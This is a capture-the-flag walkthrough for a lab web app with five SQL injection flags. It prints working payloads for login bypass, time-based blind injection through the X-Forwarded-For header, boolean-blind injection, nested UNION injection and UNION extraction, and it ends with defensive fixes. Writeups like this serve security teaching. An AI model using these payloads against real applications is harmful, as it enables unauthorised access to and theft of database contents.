# SQHell

![111 SQHell](../assets/sqhell.jpg)

- **Room:** https://tryhackme.com/room/sqhell
- **Difficulty:** Medium
- **Duration:** 75 min
- **Type:** Challenge — one blog web app, five SQL injection flags; no shell or privilege escalation
- **Creator:** Not stated on the room page (one walkthrough names Adam Langley — single-source)
- **Official description:** "Try and find all the flags in the SQL Injections"

## Learning objectives

- Bypass a login with a tautology injection (`' OR 1=1-- -`).
- Extract data with time-based blind SQL injection through a logged `X-Forwarded-For` header, using `SLEEP()` and `SUBSTR()` character by character.
- Extract data with boolean-based blind SQL injection through a username-availability JSON endpoint.
- Use UNION-based injection: find the column count, discover visible columns, and read from the `flag` table.
- Understand "SQL inception" — a returned value that is itself executed as a second query, so a whole query can be injected as a string.
- Automate blind extraction with Python `requests` instead of guessing by hand.

## Tools used

`nmap`, browser with view-source, `curl`, Burp Suite (optional, for the header injection), and Python 3 with `requests` for the two blind-extraction scripts. No sqlmap — every payload here is manual.

## Diagrams

### Five injection points, five flags

```mermaid
flowchart TD
    A[Blog web app on port 80] --> B[Login form]
    A --> C[Terms page logs IP header]
    A --> D[Register user-check JSON]
    A --> E["/user?id="]
    A --> F["/post?id="]
    B --> G[Flag 1: auth bypass]
    C --> H[Flag 2: time-based blind]
    D --> I[Flag 3: boolean-based blind]
    E --> J[Flag 4: SQL inception]
    F --> K[Flag 5: UNION-based]
    H --> L[(flag table, flag column)]
    I --> L
    J --> L
    K --> L
```

*Diagram: each flag lives behind a different injection type; unless shown on the page, flags sit in the `flag` table's `flag` column. Diagram created for this writeup.*

### The blind extraction loop

```mermaid
flowchart TD
    A[Pick position i and candidate character c] --> B["Send SUBSTR(flag,i,1)='c' payload"]
    B --> C{Signal?}
    C -->|Flag 2: response delayed by SLEEP| D[Character correct — append it]
    C -->|Flag 3: available=false| D
    C -->|No signal| E[Try next character]
    E --> B
    D --> F{Flag complete?}
    F -->|No| A
    F -->|Yes| G[Submit flag]
```

*Diagram: blind injection leaks one bit per request — a delay or a true/false answer — and a script turns that into the full flag. Diagram created for this writeup.*

## Methodology

The room text says: connect to `http://MACHINE_IP`, there are 5 flags, and unless displayed on the page the flags are stored in the `flag` table in the `flag` column. That hint tells you exactly what to `SELECT` in every blind/UNION payload below.

### Recon

```bash
nmap -sC -sV <MACHINE_IP>
```

Only two ports matter: 22/tcp OpenSSH and 80/tcp nginx serving a blog titled "Home". SSH is never used; everything happens in the web app.

### Flag 1 — Authentication bypass

On the login form, put the payload in the **username** field and anything as the password:

```text
' OR 1=1-- -
```

The leading quote closes the username string, `OR 1=1` makes the `WHERE` clause always true, and `-- -` comments out the password check. You are logged in and Flag 1 is displayed on the page. (`admin' or 1=1;-- -` also works.)

**Answer: Verify in lab** — the flag is shown on the page after the bypass; it is screenshot-only in public walkthroughs, so no value is claimed here.

### Flag 2 — Time-based blind via `X-Forwarded-For`

The terms-and-conditions page says your IP address is logged — and the logged value comes from the `X-Forwarded-For` header, which you control. Confirm injection with a sleep:

```bash
curl -H "X-Forwarded-For: 127.0.0.1' AND (SELECT * FROM (SELECT(SLEEP(5)))bAKL)-- -" \
  http://<MACHINE_IP>/terms-and-conditions
```

A ~5 second delay confirms it. Then build an oracle that sleeps only when a guessed character is right:

```text
1' AND (SELECT sleep(5) FROM flag WHERE SUBSTR(flag,1,1)='T') AND '1'='1
```

Automate with Python `requests`: for each position, try characters from `A-Z0-9{}:`, send the payload with a 2–3 second sleep, and treat a slow response as a match. The flag is 43 characters, in a `THM{FLAG2:...}`-style format.

**Answer: Verify in lab** — extract it with the script above; public walkthroughs redact the value.

### Flag 3 — Boolean-based blind via user-check

The register page checks username availability in JavaScript:

```text
GET /register/user-check?username=<name>  ->  {"available":true/false}
```

```bash
curl "http://<MACHINE_IP>/register/user-check?username=fake_user"   # {"available":true}
curl "http://<MACHINE_IP>/register/user-check?username=admin"       # {"available":false}
```

The `username` parameter is injectable, and the true/false answer is your oracle — note the inversion: a **true** condition returns `available:false` (the row "exists"):

```text
admin' AND 1=1;-- -    -> available:false
admin' AND 1=2;-- -    -> available:true
```

Extract character by character:

```text
admin' AND (substr((SELECT flag FROM flag LIMIT 0,1),<pos>,1))='<char>'-- -
```

Same Python loop as Flag 2, same charset, 43 characters, `THM{FLAG3:...}`-style format — just read the JSON instead of timing the response.

**Answer: Verify in lab** — extract it with the script above; public walkthroughs redact the value.

### Flag 4 — SQL inception on `/user?id=`

The user page (`/user?id=1`, the admin) lists the user and their posts, and `id` is injectable. The outer query has 3 columns, but normal UNION enumeration stalls — only `information_schema` is visible. The key observation: putting `1` in the first UNION column returns that user's posts. The first column's value feeds a **second query** (the posts lookup, 4 columns). So inject an entire query as a string:

```text
/user?id=0 UNION ALL SELECT "1 UNION SELECT 1,flag,4,5 from flag-- -",2,3
  FROM information_schema.tables WHERE table_schema=database()-- -
```

(URL-encode the spaces/quotes when sending with curl.) The inner query runs as the posts lookup and Flag 4 appears in the posts list. This nested-query trick is why the room calls it inception.

**Answer: Verify in lab** — read the flag from the posts list after the payload above; it is screenshot-only in public walkthroughs.

### Flag 5 — UNION-based on `/post?id=`

A post's "Read More" link goes to `/post?id=<n>`. A quote after the id errors, and `ORDER BY 5` errors while lower values work — the query has 4 columns:

```text
/post?id=0 UNION ALL SELECT 1,2,3,4-- -
/post?id=0 UNION ALL SELECT NULL,flag,NULL,NULL FROM flag-- -
```

Using id `0` means the original query returns nothing, so the injected row is what renders. Flag 5 appears on the post page.

**Answer: Verify in lab** — read the flag from the page after the UNION payload; it is screenshot-only in public walkthroughs.

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | Flag 1 | Verify in lab — displayed after login bypass with `' OR 1=1-- -` as username, any password |
| 1 | Flag 2 | Verify in lab — 43-char value extracted by time-based blind script on the `X-Forwarded-For` header at `/terms-and-conditions` |
| 1 | Flag 3 | Verify in lab — 43-char value extracted by boolean-blind script on `/register/user-check?username=` (match ⇒ `available:false`) |
| 1 | Flag 4 | Verify in lab — rendered in the posts list via the inception payload on `/user?id=` |
| 1 | Flag 5 | Verify in lab — rendered on the post page via `0 UNION ALL SELECT NULL,flag,NULL,NULL FROM flag-- -` on `/post?id=` |

Note: Verification — slug `sqhell`, Medium difficulty and 75 min duration verified against the completed-room card; description and the five Flag questions verified against the official room page. Caveats: all five flag values are redacted or screenshot-only in every public walkthrough, so they are marked Verify in lab with the exact retrieval method rather than claimed. Creator is single-source. Payload variants between walkthroughs are equivalent; the set above is cross-checked. Not to be confused with the Advent of Cyber side-quest rooms (SQ1, SQ2, …), which are different rooms.

## Key takeaways

- **Every input is an injection surface** — form fields, GET parameters, JSON helper endpoints, and even a logging header like `X-Forwarded-For`.
- **Blind does not mean safe.** A boolean answer or a response delay leaks data one character at a time, and a short script makes extraction practical.
- **UNION needs two facts first:** column count (`ORDER BY` / NULL padding) and which columns are visible on the page.
- **Watch where returned values are reused.** The inception flag worked because one query's output became another query's input — second-order flows turn dead ends into extraction.
- **Fix:** parameterised queries / prepared statements everywhere (headers included), validate and allow-list input, and give the app a least-privilege database account that cannot read tables it does not need.

## Sources

- Official room: https://tryhackme.com/room/sqhell
